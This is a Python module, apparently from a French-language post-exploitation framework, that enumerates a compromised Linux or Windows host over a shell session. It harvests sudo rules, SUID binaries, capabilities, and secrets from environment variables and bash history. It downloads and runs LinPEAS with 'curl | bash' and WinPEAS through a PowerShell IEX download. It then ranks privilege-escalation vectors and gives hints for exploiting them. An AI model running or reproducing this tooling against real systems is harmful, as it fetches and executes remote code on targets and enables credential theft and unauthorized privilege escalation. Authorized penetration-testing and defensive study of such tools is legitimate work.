"""
Module  : local_enum.py
Description : Énumération locale post-accès — LinPEAS/WinPEAS + commandes manuelles.
              Détecte l'OS, collecte infos système, users, réseau, services, cron,
              SUID, et parse la sortie LinPEAS pour prioriser les vecteurs d'attaque.
"""

import re
import json
from typing import Dict, List, Any, Optional

try:
    from tool_style import ToolStyle
except ImportError:
    class ToolStyle:
        def notify_info(self, m):    print(f"[*] {m}")
        def notify_success(self, m): print(f"[+] {m}")
        def notify_warning(self, m): print(f"[!] {m}")
        def notify_error(self, m):   print(f"[-] {m}")
        def notify_found(self, m):   print(f"[>>] {m}")

from shell_session import ShellSession

# Catégories LinPEAS considérées critiques dans la sortie
_LINPEAS_HOT = [
    "99%", "95%", "interesting", "writable", "NOPASSWD",
    "suid", "sgid", "CVE", "password", "credential",
    "secret", "token", "key", "passwd", "shadow",
]

LINPEAS_URL  = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh"
WINPEAS_URL  = "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASx64.exe"


class LocalEnumerator:

    def __init__(self, session: ShellSession):
        self.session = session
        self.style   = ToolStyle()
        self.results: Dict[str, Any] = {}

    # ── Point d'entrée principal ────────────────────────────────────────────
    def enumerate(self, run_linpeas: bool = True) -> Dict[str, Any]:
        """Lance l'énumération complète et retourne un rapport structuré."""
        self.style.notify_info("Démarrage de l'énumération locale...")

        os_info = self._detect_os()
        self.results["os"] = os_info
        platform = os_info.get("platform", "linux")

        self.style.notify_info(f"Plateforme détectée : {platform.upper()}")

        if platform == "windows":
            self.results.update(self._enum_windows())
            if run_linpeas:
                self.results["winpeas"] = self._run_winpeas()
        else:
            self.results.update(self._enum_linux())
            if run_linpeas:
                self.results["linpeas"] = self._run_linpeas()

        self.results["findings"] = self._prioritize_findings()
        self.style.notify_success(
            f"Énumération terminée — {len(self.results['findings'])} vecteur(s) identifié(s)."
        )
        return self.results

    # ── Détection OS ────────────────────────────────────────────────────────
    def _detect_os(self) -> Dict[str, Any]:
        out, _ = self.session.exec("uname -a 2>/dev/null || ver")
        if "windows" in out.lower() or "microsoft" in out.lower():
            ver, _ = self.session.exec("systeminfo | findstr /B /C:\"OS\"")
            return {"platform": "windows", "raw": out, "version": ver}

        kernel, _  = self.session.exec("uname -r")
        distro, _  = self.session.exec(
            "cat /etc/os-release 2>/dev/null | grep PRETTY_NAME | cut -d= -f2 | tr -d '\"'"
        )
        arch, _    = self.session.exec("uname -m")
        hostname, _= self.session.exec("hostname")
        return {
            "platform": "linux",
            "kernel":   kernel,
            "distro":   distro,
            "arch":     arch,
            "hostname": hostname,
            "raw":      out,
        }

    # ── Énumération Linux ───────────────────────────────────────────────────
    def _enum_linux(self) -> Dict[str, Any]:
        self.style.notify_info("Énumération Linux en cours...")
        s = self.session.exec

        users_out,  _ = s("cat /etc/passwd | grep -v nologin | grep -v false")
        whoami_out, _ = s("id && whoami")
        sudo_out,   _ = s("sudo -l 2>/dev/null")
        suid_out,   _ = s("find / -perm -4000 -type f 2>/dev/null")
        sgid_out,   _ = s("find / -perm -2000 -type f 2>/dev/null")
        cron_out,   _ = s("crontab -l 2>/dev/null; cat /etc/cron* /etc/cron.d/* 2>/dev/null")
        services_out, _ = s("systemctl list-units --type=service --state=running 2>/dev/null | head -30")
        network_out, _  = s("ip a 2>/dev/null || ifconfig 2>/dev/null")
        ports_out,  _   = s("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null")
        env_out,    _   = s("env 2>/dev/null | grep -iE 'pass|secret|key|token|api'")
        history_out, _  = s("cat ~/.bash_history 2>/dev/null | tail -30")
        world_write, _  = s("find / -writable -type f -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -20")
        caps_out,   _   = s("getcap -r / 2>/dev/null")
        nfs_out,    _   = s("cat /etc/exports 2>/dev/null")

        return {
            "current_user": whoami_out,
            "users":        self._parse_users(users_out),
            "sudo":         sudo_out,
            "suid_files":   [l for l in suid_out.splitlines() if l.strip()],
            "sgid_files":   [l for l in sgid_out.splitlines() if l.strip()],
            "cron":         cron_out,
            "services":     services_out,
            "network":      network_out,
            "open_ports":   ports_out,
            "env_secrets":  [l for l in env_out.splitlines() if l.strip()],
            "history":      [l for l in history_out.splitlines() if l.strip()],
            "world_writable": [l for l in world_write.splitlines() if l.strip()],
            "capabilities": [l for l in caps_out.splitlines() if l.strip()],
            "nfs_exports":  nfs_out,
        }

    def _parse_users(self, passwd_out: str) -> List[Dict]:
        users = []
        for line in passwd_out.splitlines():
            parts = line.split(":")
            if len(parts) >= 7:
                uid = int(parts[2]) if parts[2].isdigit() else -1
                users.append({
                    "name":  parts[0],
                    "uid":   uid,
                    "home":  parts[5],
                    "shell": parts[6],
                    "privileged": uid == 0 or uid < 0,
                })
        return users

    # ── Énumération Windows ─────────────────────────────────────────────────
    def _enum_windows(self) -> Dict[str, Any]:
        self.style.notify_info("Énumération Windows en cours...")
        s = self.session.exec

        whoami_out, _ = s("whoami /all")
        users_out,  _ = s("net user")
        groups_out, _ = s("net localgroup administrators")
        services_out, _ = s('sc query state= all | findstr "SERVICE_NAME"')
        unquoted, _   = s(
            'wmic service get name,pathname,startmode | '
            'findstr /i "auto" | findstr /i /v "c:\\\\windows\\\\"'
        )
        sched_out, _  = s("schtasks /query /fo LIST /v 2>nul | findstr /B /C:\"Task To Run\"")
        reg_run, _    = s(
            "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run 2>nul"
        )
        ports_out, _  = s("netstat -ano | findstr LISTENING")
        env_out, _    = s("set | findstr /i \"pass secret key token api\"")

        return {
            "current_user":      whoami_out,
            "users":             users_out,
            "admin_group":       groups_out,
            "services":          services_out,
            "unquoted_services": unquoted,
            "scheduled_tasks":   sched_out,
            "registry_run":      reg_run,
            "open_ports":        ports_out,
            "env_secrets":       [l for l in env_out.splitlines() if l.strip()],
        }

    # ── LinPEAS ─────────────────────────────────────────────────────────────
    def _run_linpeas(self) -> Dict[str, Any]:
        self.style.notify_info("Téléchargement et exécution de LinPEAS...")

        # Télécharge et exécute en mémoire (pas de dépôt sur disque)
        cmd = f"curl -sL {LINPEAS_URL} | bash 2>/dev/null"
        out, err = self.session.exec(cmd, timeout=180)

        if not out and err:
            # Fallback wget
            cmd = f"wget -qO- {LINPEAS_URL} | bash 2>/dev/null"
            out, err = self.session.exec(cmd, timeout=180)

        if not out:
            self.style.notify_warning("LinPEAS inaccessible (pas de curl/wget ou pas d'internet).")
            return {"available": False, "findings": []}

        self.style.notify_success("LinPEAS exécuté — parsing des résultats critiques...")
        findings = self._parse_linpeas(out)
        return {"available": True, "raw_lines": len(out.splitlines()), "findings": findings}

    def _run_winpeas(self) -> Dict[str, Any]:
        self.style.notify_info("Téléchargement de WinPEAS...")
        out, err = self.session.exec(
            f'powershell -c "IEX(New-Object Net.WebClient).DownloadString(\\"{WINPEAS_URL}\\")" 2>nul',
            timeout=180
        )
        if not out:
            return {"available": False, "findings": []}
        findings = [l.strip() for l in out.splitlines()
                    if any(k in l.lower() for k in _LINPEAS_HOT)]
        return {"available": True, "raw_lines": len(out.splitlines()), "findings": findings[:50]}

    def _parse_linpeas(self, raw: str) -> List[Dict]:
        """Extrait les lignes à fort potentiel de la sortie LinPEAS."""
        findings = []
        for line in raw.splitlines():
            clean = re.sub(r"\x1b\[[0-9;]*m", "", line).strip()
            if not clean:
                continue
            score = sum(1 for kw in _LINPEAS_HOT if kw.lower() in clean.lower())
            if score > 0:
                findings.append({
                    "line":  clean[:200],
                    "score": score,
                })
        findings.sort(key=lambda x: x["score"], reverse=True)
        return findings[:60]

    # ── Priorisation des vecteurs ────────────────────────────────────────────
    def _prioritize_findings(self) -> List[Dict]:
        """Analyse les données collectées et génère une liste de vecteurs d'attaque."""
        vectors = []

        # SUDO sans mot de passe
        sudo = self.results.get("sudo", "")
        if "NOPASSWD" in sudo:
            binaries = re.findall(r"NOPASSWD:\s*(\S+)", sudo)
            for b in binaries:
                vectors.append({
                    "type":     "SUDO_NOPASSWD",
                    "severity": "CRITICAL",
                    "detail":   f"sudo NOPASSWD : {b}",
                    "hint":     f"sudo {b} pour escalade selon GTFOBins",
                })

        # SUID dangereux
        dangerous_suid = {
            "nmap", "vim", "vi", "find", "bash", "sh", "python", "python3",
            "perl", "ruby", "php", "env", "cp", "mv", "awk", "less", "more",
            "man", "ftp", "gdb", "strace", "tee", "wget", "curl",
        }
        for f in self.results.get("suid_files", []):
            bin_name = f.split("/")[-1].lower()
            if bin_name in dangerous_suid:
                vectors.append({
                    "type":     "SUID_DANGEROUS",
                    "severity": "HIGH",
                    "detail":   f"SUID dangereux : {f}",
                    "hint":     f"GTFOBins: {bin_name} → privesc possible",
                })

        # Capabilities exploitables
        dangerous_caps = {"cap_setuid", "cap_net_raw", "cap_dac_read_search", "cap_sys_admin"}
        for cap_line in self.results.get("capabilities", []):
            if any(c in cap_line.lower() for c in dangerous_caps):
                vectors.append({
                    "type":     "CAPABILITY",
                    "severity": "HIGH",
                    "detail":   cap_line,
                    "hint":     "Capability exploitable pour lecture fichiers ou setuid",
                })

        # Variables d'environnement contenant des secrets
        for secret in self.results.get("env_secrets", []):
            vectors.append({
                "type":     "ENV_SECRET",
                "severity": "MEDIUM",
                "detail":   secret[:100],
                "hint":     "Credential ou token en clair dans l'environnement",
            })

        # NFS no_root_squash
        nfs = self.results.get("nfs_exports", "")
        if "no_root_squash" in nfs.lower():
            vectors.append({
                "type":     "NFS_NO_ROOT_SQUASH",
                "severity": "CRITICAL",
                "detail":   "NFS export avec no_root_squash détecté",
                "hint":     "Monter le partage en tant que root depuis attaquant",
            })

        # Services unquotés (Windows)
        unquoted = self.results.get("unquoted_services", "")
        if unquoted.strip():
            vectors.append({
                "type":     "UNQUOTED_SERVICE",
                "severity": "HIGH",
                "detail":   "Service(s) avec chemin non-quoté détecté(s)",
                "hint":     "Placer un exécutable dans le chemin pour hijack",
            })

        # Trouver des credentials dans l'historique
        for h in self.results.get("history", []):
            if re.search(r"pass(word)?|secret|token|key", h, re.I):
                vectors.append({
                    "type":     "HISTORY_CRED",
                    "severity": "MEDIUM",
                    "detail":   h[:120],
                    "hint":     "Credential potentiel dans l'historique bash",
                })

        # LinPEAS findings critiques
        linpeas = self.results.get("linpeas", {})
        for f in linpeas.get("findings", [])[:10]:
            if f["score"] >= 2:
                vectors.append({
                    "type":     "LINPEAS_CRITICAL",
                    "severity": "HIGH" if f["score"] >= 3 else "MEDIUM",
                    "detail":   f["line"],
                    "hint":     "Identifié par LinPEAS comme vecteur potentiel",
                })

        # Tri par sévérité
        order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        vectors.sort(key=lambda x: order.get(x["severity"], 9))
        return vectors

    # ── Affichage ────────────────────────────────────────────────────────────
    def display_findings(self):
        findings = self.results.get("findings", [])
        if not findings:
            self.style.notify_info("Aucun vecteur identifié.")
            return
        print(f"\n{'='*60}")
        print(f"  VECTEURS D'ATTAQUE IDENTIFIÉS ({len(findings)})")
        print(f"{'='*60}")
        for i, v in enumerate(findings, 1):
            sev = v["severity"]
            col = {"CRITICAL": "[-CRIT-]", "HIGH": "[ HIGH ]",
                   "MEDIUM":   "[ MED  ]", "LOW": "[ LOW  ]"}.get(sev, "[  ?  ]")
            print(f"\n  {i:02d}. {col} {v['type']}")
            print(f"       {v['detail']}")
            print(f"       Hint : {v['hint']}")
        print()
